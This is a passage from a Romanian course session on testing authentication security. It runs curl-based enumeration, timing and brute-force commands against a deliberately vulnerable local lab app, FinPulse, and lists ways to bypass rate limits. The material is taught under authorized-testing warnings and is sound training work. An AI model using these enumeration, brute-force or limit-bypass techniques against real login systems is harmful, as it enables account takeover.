# Sesiunea 3: Reziliența Autentificării, Ciclul Sesiunii și Verificarea JWT

<div style="display: flex; gap: 12px; flex-wrap: wrap; margin: 1.5rem 0 0.5rem 0;">
  <a href="/pdfs/sessions/security-testing-owasp/session-3.pdf" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M5 20h14v-2H5v2zm0-10h4V4h6v6h4l-7 7-7-7z"/></svg>Vizualizează suportul de curs (PDF)</a>
  <a href="https://github.com/gdatcu/qualiadept-security-testing-owasp" class="download-btn" target="_blank" rel="noopener noreferrer"><svg viewBox="0 0 24 24"><path d="M12 2A10 10 0 0 0 2 12c0 4.42 2.87 8.17 6.84 9.5.5.08.66-.23.66-.5v-1.69c-2.77.6-3.36-1.34-3.36-1.34-.46-1.16-1.11-1.47-1.11-1.47-.91-.62.07-.6.07-.6 1 .07 1.53 1.03 1.53 1.03.87 1.52 2.34 1.07 2.91.83.09-.65.35-1.09.63-1.34-2.22-.25-4.55-1.11-4.55-4.92 0-1.11.38-2 1.03-2.71-.1-.25-.45-1.29.1-2.64 0 0 .84-.27 2.75 1.02.79-.22 1.65-.33 2.5-.33.85 0 1.71.11 2.5.33 1.91-1.29 2.75-1.02 2.75-1.02.55 1.35.2 2.39.1 2.64.65.71 1.03 1.6 1.03 2.71 0 3.82-2.34 4.66-4.57 4.91.36.31.69.92.69 1.85V21c0 .27.16.59.67.5C19.14 20.16 22 16.42 22 12A10 10 0 0 0 12 2z"/></svg>Laborator FinPulse pe GitHub</a>
</div>

În primele două sesiuni ai construit harta FinPulse (Sesiunea 1) și ai verificat ce trimite serverul „din oficiu” (Sesiunea 2). Acum intri pe ușa principală a aplicației: **login-ul**. Autentificarea răspunde la întrebarea „cine ești?”, iar managementul sesiunii decide **cât timp** și **cât de sigur** rămâne valabil răspunsul la acea întrebare. Un singur defect aici (un mesaj de eroare prea vorbăreț, un logout care nu revocă nimic, un token de resetare previzibil, un JWT acceptat fără semnătură) transformă o parolă ghicită sau un token copiat într-un cont compromis, de multe ori fără nicio urmă în log-uri. Este categoria **A07** în OWASP Top 10, atât în ediția 2021, cât și în 2025.

**La finalul acestei sesiuni vei putea:**

- să explici diferența dintre **identificare**, **autentificare**, **sesiune** și **autorizare** și să recunoști unde se termină una și începe cealaltă într-un flux real;
- să testezi login-ul pentru **enumerarea utilizatorilor** (mesaj, cod de stare, timp de răspuns, lungimea răspunsului) și pentru **brute force** și **credential stuffing**, inclusiv limitarea ratei cu `429 Too Many Requests` și `Retry-After`;
- să verifici **politica de parole**, **schimbarea parolei** (re-autentificare, revocarea celorlalte sesiuni) și **resetarea parolei** (token aleator, de unică folosință, cu expirare scurtă, livrat doar pe email);
- să auditezi **ciclul de viață al sesiunii**: crearea și rotirea identificatorului, durata, logout-ul și revocarea pe server, **flag-urile cookie-ului** (`HttpOnly`, `Secure`, `SameSite`, `Max-Age`);
- să desfaci un **JWT** în bucăți fără unelte online, să înțelegi fiecare claim și să testezi atacurile clasice: `alg: none`, semnătură modificată, secret slab ghicit offline, token expirat, utilizator inexistent;
- să compari modul **vulnerabil** cu modul **securizat** al FinPulse, să scrii rapoartele de vulnerabilitate cu CVSS 4.0 și testele de regresie Playwright pentru fiecare problemă;
- să construiești o matrice de testare a autentificării mapată pe **OWASP WSTG**, **ASVS 5.0** și **CWE**.

::: danger ⚖️ Doar pe medii autorizate
Toate cererile din această sesiune merg **exclusiv** către laboratorul FinPulse local (`http://localhost:3000` vulnerabil, `http://localhost:3001` securizat). Testele de autentificare sunt cele mai ușor de confundat cu un atac real: zece parole greșite trimise către contul altcuiva, pe un site care nu îți aparține, **sunt** o tentativă de acces neautorizat, indiferent de intenție. Nu încerca niciodată parole, coduri de resetare sau token-uri falsificate pe servicii reale, nici pe propriul cont de la bancă „doar ca să vezi dacă au rate limiting”. Nu lipi token-uri reale (JWT, cookie-uri, fișiere HAR) în site-uri de decodare online: un token valid **este** o parolă temporară. În laborator, toate conturile, parolele și secretele sunt false și publice.
:::

> 💡 Știai că? În OWASP Top 10:2021 categoria se numește **A07 Identification and Authentication Failures**, iar în ediția **2025** a rămas pe **locul 7**, cu numele scurtat la **A07 Authentication Failures**. Numerotarea din syllabus-ul cursului (2021) și cea nouă coincid aici, deci nu ai nimic de convertit. Comenzile marcate cu promptul `qa@finpulse-lab:~$` fac parte din scripturile `examples/s3/` ale cursului. Fiecare bloc de laborator arată **ieșirea reală** a scriptului, rulat în GitHub Actions în ambele moduri (workflow-ul `transcripts`, run 48085329303, commit `175f143`, 8 decembrie 2026; link-urile complete ale rulărilor CI sunt în 8.3). Valorile variabile (token-uri, `jti`, timpi, minutul Unix, datele din header-e) diferă la fiecare rulare; restul ieșirii trebuie să coincidă cu ce obții tu.

## Capitolul 1: Identitate, autentificare și sesiune – vocabularul testerului 🪪

::: info 🧠 Perspectivă
În cursul de Testare Manuală ai testat login-ul ca pe orice formular: câmpuri obligatorii, mesaje de validare, „Remember me”, redirecționarea după succes. În cursurile de automatizare (Python, Java/Kotlin) ai scris fixture-uri care fac login o dată și refolosesc token-ul în toate testele. Acum privim același flux ca un atacator răbdător: ce află din răspunsuri, de câte ori poate încerca, ce poate face cu un token copiat și cât timp îl poate folosi.
:::

### 1.1 Patru întrebări diferite, patru controale diferite

Un singur clic pe „Intră în cont” declanșează patru decizii pe care un tester trebuie să le separe în minte, pentru că fiecare se strică în alt fel:

![Fig. 1 — Lanțul identității: de la „cine pretinzi că ești” la „ce ai voie să faci”](/images/sessions/security-testing-owasp/sec_s3/fig01_identity_chain.png)
<span class="image-caption">**Fig. 1** — Lanțul identității: de la „cine pretinzi că ești” la „ce ai voie să faci”:</span>

- **Identificarea** este pretenția: „sunt `alice@alpha.finpulse.test`”. Nu dovedește nimic; de aceea răspunsul serverului la o identitate inexistentă nu trebuie să difere de cel la o identitate existentă (Capitolul 2).
- **Autentificarea** este dovada: parola, un cod TOTP, o cheie hardware, un passkey. Aici testezi politica de parole, limitarea încercărilor, resetarea și MFA.
- **Sesiunea** este „memoria” dovezii: un cookie de sesiune sau un token (JWT) care îi spune serverului, la fiecare cerere, că dovada a fost deja făcută. Aici testezi durata, rotirea, logout-ul, revocarea și flag-urile cookie-ului.
- **Autorizarea** este decizia pentru fiecare cerere: „Alice are voie să citească raportul 1043402?”. Este subiectul Sesiunii 4 (BOLA, BFLA, RBAC).
- **Concluzia:** un defect în orice verigă anulează verigile de după. Un JWT falsificat (sesiune) face inutilă cea mai bună politică de parole (autentificare), iar un `role` citit din token (sesiune) strică autorizarea.

### 1.2 Sesiune „stateful” vs. token „stateless”

| | Sesiune pe server (stateful) | Token autonom (stateless, de ex. JWT) |
|---|---|---|
| Ce ține clientul | un identificator aleator (`sid=7f3c…`), fără sens în sine | un token care **conține** datele (`sub`, `role`, `exp`) și o semnătură |
| Unde e adevărul | în baza de date / Redis a serverului | în token; serverul doar verifică semnătura |
| Logout | ștergi rândul din tabelă: identificatorul nu mai valorează nimic | token-ul rămâne valid până la `exp`, **dacă** serverul nu ține o listă de revocare |
| Schimbarea rolului | are efect imediat | are efect doar la următorul token, **dacă** serverul citește rolul din token |
| Ce testezi în plus | fixarea sesiunii, entropia identificatorului | semnătura, algoritmul, `exp`/`iss`/`aud`, revocarea, claims de încredere |

FinPulse folosește **ambele canale cu același token**: API-ul primește `Authorization: Bearer <JWT>`, iar interfața web primește același JWT în cookie-ul `fp_session`. Este o arhitectură foarte frecventă în aplicațiile SaaS moderne și exact de aceea o folosim: combină problemele ambelor lumi.

::: tip 💡 Analogia QualiAdept: Brățara de la festival
La intrarea într-un festival îți arăți biletul și buletinul (**autentificarea**), apoi primești o brățară (**sesiunea**). De acolo înainte, nimeni nu-ți mai cere buletinul: paznicii se uită doar la brățară. Întrebările unui tester sunt aceleași ca ale organizatorului: se poate falsifica brățara (semnătura JWT)? Se poate scrie pe ea „VIP” cu markerul (`"role":"admin"` în payload)? Brățara expiră la sfârșitul zilei (`exp`)? Dacă cineva pleacă și îi dă brățara altcuiva, mai intră (logout fără revocare)? Iar dacă ai pierdut biletul și ceri unul nou la casă, ți-l dau doar pe baza numelui (resetarea parolei)?
:::

### 1.3 Harta A07 pe standardele pe care le folosim

![Fig. 2 — A07 pe hartă: OWASP Top 10, ASVS 5.0, WSTG și CWE](/images/sessions/security-testing-owasp/sec_s3/fig02_a07_map.png)
<span class="image-caption">**Fig. 2** — A07 pe hartă: OWASP Top 10, ASVS 5.0, WSTG și CWE:</span>

- **OWASP Top 10:** A07:2021 *Identification and Authentication Failures* → A07:2025 *Authentication Failures* (același loc, nume mai scurt).
- **ASVS 5.0** împarte subiectul în trei capitole: **V6 Authentication** (parole, rate limiting, MFA, resetare), **V7 Session Management** (durată, logout, revocare, cookie-uri) și **V9 Self-contained Tokens** (validarea JWT: semnătură, algoritm, `exp`, audiență). OAuth și OIDC au capitolul lor, **V10**.
- **WSTG** are două familii: `WSTG-ATHN-*` (autentificare) și `WSTG-SESS-*` (sesiune), plus `WSTG-IDNT-04` (enumerarea conturilor).
- **CWE:** CWE-204 (răspunsuri diferite observabile), CWE-307 (încercări nelimitate), CWE-521 (politică de parole slabă), CWE-620 (schimbare de parolă fără verificare), CWE-640 (recuperare slabă a parolei), CWE-613 (expirare insuficientă a sesiunii), CWE-614 / CWE-1004 / CWE-1275 (flag-urile `Secure`, `HttpOnly`, `SameSite`), CWE-347 (semnătură neverificată corect), CWE-384 (fixarea sesiunii).
- **Concluzia:** fiecare test din sesiune are o „adresă” în toate aceste standarde. În rapoarte o treci complet: auditorii, echipa de dezvoltare și managementul caută după standarde diferite.

### 1.4 Ce înseamnă „A07” în FinPulse: inventarul suprafeței

Din Matricea Suprafeței de Atac (Sesiunea 1) extragem rândurile care țin de identitate. Toate rutele sunt sub `/api/v1/auth/`, cu excepția celor de profil, care consumă token-ul:

| Rută FinPulse | Ce face | Ce testăm în S3 | WSTG |
|---|---|---|---|
| `POST /api/v1/auth/login` | email + parolă → JWT + cookie `fp_session` | enumerare, brute force, 429, cookie, JWT | ATHN-03, IDNT-04, SESS-02 |
| `POST /api/v1/auth/logout` | închide sesiunea | revocarea pe server | SESS-06 |
| `POST /api/v1/auth/change-password` | parolă nouă pentru utilizatorul autentificat | re-autentificare, politică, revocarea celorlalte sesiuni | ATHN-09, ATHN-07 |
| `POST /api/v1/auth/forgot` | cere resetarea parolei | enumerare, token expus | ATHN-09, IDNT-04 |
| `POST /api/v1/auth/reset` | token + parolă nouă | token previzibil, reutilizabil, fără expirare | ATHN-09 |
| `GET /api/v1/profile`, `GET /api/v1/admin/users` | consumă JWT-ul | ce token-uri sunt acceptate | SESS-10 |
| `GET /__lab/mailbox?to=…` | „inboxul” laboratorului (doar securizat) | unde ajunge link-ul de resetare | – |

> 💡 Știai că? Pagina actuală a Sesiunii 3 de pe platformă folosea ca exemplu rutele `GET /api/v1/workspace` și `GET /api/v1/admin/audit-logs`. În laboratorul FinPulse ele nu există; echivalentele reale sunt `GET /api/v1/profile` (orice utilizator autentificat) și `GET /api/v1/admin/users` (rută de administrare). Ideea testelor este aceeași.

## Capitolul 2: Login-ul sub lupă – enumerare, brute force și rate limiting 🔐

::: info 🧠 Perspectivă
Login-ul este singura rută a aplicației pe care oricine de pe Internet o poate apela de câte ori vrea, fără niciun cont. De aceea primele două întrebări ale unui atacator sunt banale: „există contul acesta?” și „câte parole pot încerca?”. Dacă aplicația răspunde la prima și nu limitează a doua, restul atacului este doar o chestiune de timp și de liste de parole scăpate din alte breșe.
:::

### 2.1 Enumerarea utilizatorilor: toate „oracolele”

Enumerarea înseamnă că aplicația îți spune, direct sau indirect, dacă o adresă de email are cont. Mesajul de eroare este doar cel mai evident canal:

![Fig. 3 — Oracolele de enumerare: șase locuri unde aplicația poate „vorbi”](/images/sessions/security-testing-owasp/sec_s3/fig03_enum_oracles.png)
<span class="image-caption">**Fig. 3** — Oracolele de enumerare: șase locuri unde aplicația poate „vorbi”:</span>

- **Mesajul:** „User not found” vs. „Wrong password”. Cel mai frecvent și cel mai ușor de testat.
- **Codul de stare:** `404` pentru cont inexistent și `401` pentru parolă greșită, chiar cu mesaje identice.
- **Timpul de răspuns:** dacă pentru un cont inexistent serverul nu mai calculează hash-ul parolei, răspunsul vine vizibil mai repede. Cu bcrypt sau Argon2, diferența este de zeci sau sute de milisecunde.
- **Lungimea și structura răspunsului:** un câmp în plus, un header `Set-Cookie` în plus, o redirecționare diferită.
- **Celelalte uși:** formularul „Am uitat parola” („Nu există cont cu acest email”), înregistrarea („Email deja folosit”), API-urile de căutare a prietenilor sau de verificare a disponibilității (Bonus B.3, Twitter).
- **Concluzia:** testul de enumerare compară **perechi** de răspunsuri pe toate aceste canale, nu doar textul afișat în interfață.

::: info 🧪 Laborator FinPulse: enumerarea la login, vulnerabil vs. securizat
Scriptul `s3_01_login_enum.sh` trimite trei cereri de login (cont inexistent, parolă greșită, corp incomplet) și apoi măsoară timpul de răspuns pentru câte trei încercări pe fiecare tip de cont.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"nobody@alpha.finpulse.test","password":"x"}'
{"error":"invalid_credentials","message":"User not found"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"wrong-pw"}'
{"error":"invalid_credentials","message":"Wrong password"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test"}'
{"error":"bad_request","message":"email and password are required"}
HTTP 400

qa@finpulse-lab:~$ for e in nobody@alpha.finpulse.test alice@alpha.finpulse.test; \
  do for i in 1 2 3; do curl -s -o /dev/null -w \
  "$e  %{http_code}  %{time_total}s\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"$e\",\"password\":\"wrong-$i\"}"; done; done
nobody@alpha.finpulse.test  401  0.000743s
nobody@alpha.finpulse.test  401  0.000722s
nobody@alpha.finpulse.test  401  0.001204s
alice@alpha.finpulse.test  401  0.000756s
alice@alpha.finpulse.test  401  0.000731s
alice@alpha.finpulse.test  401  0.000718s
```

Aceleași cereri pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"nobody@alpha.finpulse.test","password":"x"}'
{"error":"invalid_credentials","message":"Invalid email or password"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"wrong-pw"}'
{"error":"invalid_credentials","message":"Invalid email or password"}
HTTP 401

qa@finpulse-lab:~$ curl -s -w "\nHTTP %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test"}'
{"error":"bad_request","message":"email and password are required"}
HTTP 400

qa@finpulse-lab:~$ for e in nobody@alpha.finpulse.test alice@alpha.finpulse.test; \
  do for i in 1 2 3; do curl -s -o /dev/null -w \
  "$e  %{http_code}  %{time_total}s\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  "{\"email\":\"$e\",\"password\":\"wrong-$i\"}"; done; done
nobody@alpha.finpulse.test  401  0.454995s
nobody@alpha.finpulse.test  401  0.472617s
nobody@alpha.finpulse.test  401  0.460170s
alice@alpha.finpulse.test  401  0.466322s
alice@alpha.finpulse.test  401  0.465055s
alice@alpha.finpulse.test  401  0.466167s
```

- **Mesajele:** în vulnerabil, contul inexistent primește `401` cu `"message":"User not found"`, iar parola greșită pentru Alice primește `401` cu `"message":"Wrong password"`. Codul de stare este același, dar mesajul confirmă că `alice@alpha.finpulse.test` există. În securizat, ambele primesc exact același corp: `{"error":"invalid_credentials","message":"Invalid email or password"}`.
- **Corpul incomplet** (lipsește parola) primește în ambele moduri `400` cu `email and password are required`: validarea de format nu are voie să depindă de existența contului, iar aici nu depinde.
- **Timpul:** în modul vulnerabil, parolele sunt stocate cu MD5 (Sesiunea 7), un hash de ordinul microsecundelor, deci diferența de timp dintre cele două ramuri este neglijabilă și „ascunsă” de zgomotul rețelei. În modul securizat, ambele ramuri calculează un hash **Argon2id** (pentru un cont inexistent, contra unui hash fals precalculat, `DUMMY_HASH`), deci ambele durează comparabil, de ordinul sutelor de milisecunde. În rularea CI de referință: vulnerabil ≈ 0,7–1,2 ms pe ambele ramuri, securizat ≈ 455–473 ms pe ambele ramuri (timpii diferă la fiecare rulare; contează că ramurile sunt egale între ele, nu valoarea absolută). În aplicațiile reale cu bcrypt, exact ramura „cont inexistent, nu mai calculez hash-ul” produce cea mai fiabilă enumerare prin timp.
:::

::: warning 🕵️ Ochiul de Tester: Măsoară timpul corect, nu o singură dată
Un singur `time_total` nu dovedește nimic: rețeaua, cache-ul și garbage collector-ul pot produce diferențe mai mari decât cea căutată. Trimite cel puțin 10–20 de cereri pentru fiecare tip de cont, alternându-le, și compară **mediana**, nu media. Folosește mereu aceeași parolă greșită, de aceeași lungime. Dacă mediana pentru „cont existent” este constant mai mare cu zeci de milisecunde, ai un oracol de timp. Ai grijă la rate limiting: în modul securizat, după 5 eșecuri pe același cont și IP primești `429`, care are și el alt timp de răspuns; folosește conturi diferite sau resetează laboratorul (`POST /__lab/reset`).
:::

### 2.2 Brute force, password spraying, credential stuffing

| Atac | Ce încearcă atacatorul | Ce limitare îl oprește |
|---|---|---|
| **Brute force** | multe parole pentru **un** cont | limită pe cont (și pe cont + IP), blocare temporară progresivă |
| **Password spraying** | **o** parolă frecventă (`Primavara2026!`) pentru multe conturi | limită pe IP și pe rețea, detecție pe tipare, MFA |
| **Credential stuffing** | perechi email + parolă **reale**, scăpate din alte breșe | verificarea parolelor compromise, MFA, detecție de boți, limită pe IP / ASN |
| **Brute force pe coduri** | toate codurile de 6 cifre ale unui reset sau OTP | limită pe cod / pe cont, expirare scurtă, invalidare după N încercări (Bonus B.2, Instagram) |

![Fig. 4 — Brute force vs. credential stuffing: ce cheie de limitare oprește fiecare atac](/images/sessions/security-testing-owasp/sec_s3/fig04_attack_shapes.png)
<span class="image-caption">**Fig. 4** — Brute force vs. credential stuffing: ce cheie de limitare oprește fiecare atac:</span>

- În stânga, **brute force**: un singur cont, mii de parole. O limită pe cheia `email|IP` (ca în FinPulse securizat) îl oprește după 5 încercări.
- În mijloc, **password spraying**: aceeași parolă pe sute de conturi. Fiecare cont primește o singură încercare, deci limita pe cont nu se declanșează niciodată; ai nevoie de o limită pe IP sau de detecție globală.
- În dreapta, **credential stuffing** distribuit pe sute de IP-uri: nici limita pe cont, nici cea pe IP nu sunt suficiente singure; aici contează MFA, verificarea parolelor compromise și semnalele de bot.
- **Concluzia:** când raportezi „rate limiting OK”, precizează **cheia** pe care ai testat-o (cont, IP, cont + IP) și ce scenariu rămâne neacoperit.

### 2.3 Rate limiting: 429, Retry-After și fereastra glisantă

Limitarea ratei are un semnal standard: **`429 Too Many Requests`** (RFC 6585), ideal cu header-ul **`Retry-After`** care spune clientului după câte secunde poate reîncerca. Un `401` repetat la nesfârșit **nu** este rate limiting; nici un `200` cu un mesaj de eroare în corp, nici un `403` sau `503` fără explicație.

![Fig. 5 — Fereastra glisantă de 60 de secunde din FinPulse securizat](/images/sessions/security-testing-owasp/sec_s3/fig05_rate_limit_window.png)
<span class="image-caption">**Fig. 5** — Fereastra glisantă de 60 de secunde din FinPulse securizat:</span>

- Serverul ține, pentru fiecare cheie `email|IP`, lista momentelor încercărilor **eșuate** din ultimele 60 de secunde.
- Încercările 1–5 eșuate primesc `401` (parolă greșită). Înaintea celei de-a șasea, lista are deja 5 elemente, deci răspunsul este `429` cu `Retry-After: 60`, **chiar dacă parola este corectă**: altfel atacatorul ar ști exact când a ghicit.
- Un login reușit (înainte de blocare) golește lista pentru acea cheie.
- Adresa de email este normalizată la litere mici înainte de a forma cheia, deci `VERA@Alpha.FinPulse.test` și `vera@alpha.finpulse.test` împart același contor.
- **Concluzia:** fereastra glisantă este simplă și previzibilă; în producție se combină cu limite pe IP, blocări progresive (30 s, 1 min, 5 min…) și alertare.

::: info 🧪 Laborator FinPulse: brute force și 429, vulnerabil vs. securizat
Scriptul `s3_02_rate_limit.sh` trimite șase parole greșite pentru Vera, apoi parola corectă, apoi o variantă cu majuscule a adresei de email și, la final, un login corect pentru Alice de pe același IP.

```console
# CI 48085329303 · vulnerable · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ for i in 1 2 3 4 5 6; do printf "attempt %s -> " $i; curl -s -o \
  /dev/null -w "%{http_code}\n" -X POST "http://localhost:3000/api/v1/auth/login" \
  -H 'Content-Type: application/json' -d \
  "{\"email\":\"vera@alpha.finpulse.test\",\"password\":\"wrong-$i\"}"; done
attempt 1 -> 401
attempt 2 -> 401
attempt 3 -> 401
attempt 4 -> 401
attempt 5 -> 401
attempt 6 -> 401

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3000/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"vera@alpha.finpulse.test","password":"Viewer#2026"}' | grep -iE \
  '^(HTTP|retry-after)|^\{' | short
HTTP/1.1 200 OK
{"token":"eyJhbGciO…","user":{"id":1003,"email":"vera@alpha.finpulse.test","role":"viewe
r","tenantId":"t-alpha","displayName":"Vera Stan"}}

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "VERA@Alpha.FinPulse.test -> %{http_code}\n" -X POST \
  "http://localhost:3000/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"VERA@Alpha.FinPulse.test","password":"Viewer#2026"}'
VERA@Alpha.FinPulse.test -> 200

qa@finpulse-lab:~$ curl -s -o /dev/null -w "alice (same IP) -> %{http_code}\n" -X \
  POST "http://localhost:3000/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}'
alice (same IP) -> 200
```

Aceleași cereri pe modul securizat:

```console
# CI 48085329303 · secure · token-uri, jti, timpi: diferă la fiecare rulare
qa@finpulse-lab:~$ for i in 1 2 3 4 5 6; do printf "attempt %s -> " $i; curl -s -o \
  /dev/null -w "%{http_code}\n" -X POST "http://localhost:3001/api/v1/auth/login" \
  -H 'Content-Type: application/json' -d \
  "{\"email\":\"vera@alpha.finpulse.test\",\"password\":\"wrong-$i\"}"; done
attempt 1 -> 401
attempt 2 -> 401
attempt 3 -> 401
attempt 4 -> 401
attempt 5 -> 401
attempt 6 -> 429

qa@finpulse-lab:~$ curl -si -X POST "http://localhost:3001/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"vera@alpha.finpulse.test","password":"Viewer#2026"}' | grep -iE \
  '^(HTTP|retry-after)|^\{' | short
HTTP/1.1 429 Too Many Requests
Retry-After: 60
{"error":"too_many_requests","message":"Too many login attempts. Try again later."}

qa@finpulse-lab:~$ curl -s -o /dev/null -w \
  "VERA@Alpha.FinPulse.test -> %{http_code}\n" -X POST \
  "http://localhost:3001/api/v1/auth/login" -H 'Content-Type: application/json' -d \
  '{"email":"VERA@Alpha.FinPulse.test","password":"Viewer#2026"}'
VERA@Alpha.FinPulse.test -> 429

qa@finpulse-lab:~$ curl -s -o /dev/null -w "alice (same IP) -> %{http_code}\n" -X \
  POST "http://localhost:3001/api/v1/auth/login" -H \
  'Content-Type: application/json' -d \
  '{"email":"alice@alpha.finpulse.test","password":"Alpha#2026"}'
alice (same IP) -> 200
```

- **Vulnerabil:** toate cele șase încercări primesc `401`, iar parola corectă trimisă imediat după primește `200` și un token. Nu există nicio limită: un atacator poate încerca liste întregi de parole.
- **Securizat:** încercările 1–5 primesc `401`, a șasea primește `429`. Parola corectă trimisă imediat după primește tot `429 Too Many Requests` cu `Retry-After: 60` și `{"error":"too_many_requests","message":"Too many login attempts. Try again later."}`.
- **Varianta cu majuscule** a emailului primește `429` în securizat (contorul este comun) și `200` în vulnerabil.
- **Alice, de pe același IP,** primește `200` în ambele moduri: limita este pe `email|IP`, nu blochează alți utilizatori din aceeași rețea. Este o alegere de design corectă împotriva brute force-ului, dar înseamnă și că **password spraying** de pe un singur IP nu este limitat de această regulă; notează-l ca risc rezidual în raport.
:::

::: warning 🕵️ Ochiul de Tester: Cinci feluri de a ocoli o limită, de verificat pe staging
Pentru fiecare limită găsită, încearcă (doar pe mediul tău de test) variațiile care o ocolesc cel mai des: (1) aceeași adresă cu majuscule, spații la capete sau un `+tag` (`vera+1@…`); (2) header-e de IP controlate de client (`X-Forwarded-For`, `X-Real-IP`), dacă aplicația stă în spatele unui proxy configurat greșit; (3) alt canal de login pentru același cont (aplicația mobilă, un API vechi `/api/v0/`, SSO); (4) cereri **paralele** trimise înainte ca serverul să apuce să incrementeze contorul (vezi incidentul Instagram din Bonus și race condition-urile din Sesiunea 7); (5) resetarea contorului printr-un login reușit pe alt cont din același IP. În FinPulse, varianta (1) este acoperită, iar varianta (2) nu se aplică (cheia folosește adresa reală a conexiunii).
:::

![Foto 1 — Un lacăt cu cifru](/images/sessions/security-testing-owasp/photos/sec_s3_padlock.jpg)
<span class="image-caption">**Foto 1** — Un lacăt cu cifru. Un cifru de patru cifre are 10.000 de combinații: puține pentru un atacator care poate încerca nelimitat, multe pentru unul oprit după 5 încercări. Rate limiting-ul transformă un spațiu mic de căutare într-unul imposibil de parcurs. Sursa: Henry Söderlund, Wikimedia Commons, licență CC BY 2.0 (https://commons.wikimedia.org/wiki/File:Padlock_zero_by_Henry_S%C3%B6derlund.jpg).</span>

::: info 🧪 Exercițiu de reflexie
Codul de resetare al unei aplicații are 6 cifre (1.000.000 de valori) și expiră după 10 minute. Aplicația permite 200 de încercări pe minut pentru fiecare IP. Câte IP-uri îi trebuie unui atacator ca să parcurgă tot spațiul de coduri înainte de expirare? Ce limitare suplimentară ar face atacul imposibil, indiferent de numărul de IP-uri? (Indiciu: Bonus B.2.)
:::

## Capitolul 3: Parolele – politică, stocare și schimbare 🔑

::: info 🧠 Perspectivă
Parola este cel mai vechi factor de autentificare din informatică și, statistic, cel mai slab. Ca tester nu poți schimba comportamentul utilizatorilor, dar poți verifica dacă aplicația îi protejează de propriile alegeri (politica), dacă păstrează parolele corect (stocarea, detaliată în Sesiunea 7) și dacă momentele sensibile (schimbarea și resetarea) cer dovezi suplimentare.
:::

![Foto 2 — Fernando J. Corbató](/images/sessions/security-testing-owasp/photos/sec_s3_corbato.jpg)
<span class="image-caption">**Foto 2** — Fernando J. Corbató (1926–2019), laureat al premiului Turing. Sistemul CTSS dezvoltat la MIT sub conducerea lui la începutul anilor 1960 este considerat unul dintre primele care au folosit parole pentru conturile utilizatorilor. Mai târziu, Corbató însuși a descris parolele ca pe o soluție care a devenit „un fel de coșmar”. Sursa: Jason Dorfman, MIT CSAIL photographer, Wikimedia Commons, licență CC BY-SA 3.0 (https://commons.wikimedia.org/wiki/File:Fernando_Corbato.jpg).</span>

### 3.1 Politica de parole modernă: lungime și liste negre, nu „simboluri”

Ghidurile actuale s-au schimbat radical față de regulile „o majusculă, o cifră, un simbol, schimbare la 90 de zile”. NIST SP 800-63B (revizia 4, publicată în 2025) și OWASP ASVS 5.0 (capitolul V6) converg pe câteva reguli simple:

| Regulă | Ce verifici ca tester | Unde în standarde |
|---|---|---|
| **Lungime minimă** suficientă (ASVS: minim 8, recomandat 15; NIST: 15 pentru parola folosită ca unic factor) | o parolă de 7 caractere este respinsă; una de 64 este acceptată | ASVS V6.2, NIST 800-63B |
| **Lungime maximă generoasă** (cel puțin 64 de caractere), fără trunchiere tăcută | o frază lungă funcționează la login exact cum a fost setată | ASVS V6.2 |
| **Fără reguli de compoziție** obligatorii | „corecthorsebatterystaple-2026” este acceptată | NIST 800-63B |
| **Verificare contra parolelor compromise / frecvente** | `Password123!`, `Qwerty123456`, numele aplicației sunt respinse | ASVS V6.2, NIST 800-63B |
| **Fără expirare periodică forțată** (doar la suspiciune de compromitere) | nicio regulă „schimbă la 90 de zile” | NIST 800-63B |
| **Lipirea din manager de parole permisă** | câmpul nu blochează `paste` | ASVS V6.2 |

FinPulse securizat aplică o variantă simplificată, pentru laborator: **minim 12 caractere** și o listă neagră de 10 parole (printre ele `Password123!`, `Qwerty123456`, `Parola123456`, `FinPulse2026!`, dar și parolele publice ale conturilor de test `Alpha#2026` și `Admin#2026`), comparate fără a ține cont de litere mari sau mici. Mesajul de eroare este explicit și util: `Password must be at least 12 characters and not a commonly used password`.

> 💡 Știai că? Pentru verificarea parolelor compromise, multe aplicații folosesc serviciul **Pwned Passwords** (Have I Been Pwned) prin modelul **k-anonymity**: aplicația trimite doar primele 5 caractere ale hash-ului SHA-1 al parolei și primește lista sufixelor care încep așa, deci parola nu părăsește serverul. Ca tester, verifici că integrarea există și că eșecul serviciului extern nu blochează complet înregistrarea (*fail open* controlat și documentat, sau *fail closed*, dar decis conștient).

### 3.2 Schimbarea parolei: trei controale obligatorii

Schimbarea parolei pare o funcție banală, dar este exact ce face un atacator imediat ce a pus mâna pe o sesiune: schimbă parola ca să-l blocheze pe proprietar. De aceea fluxul are trei controale:

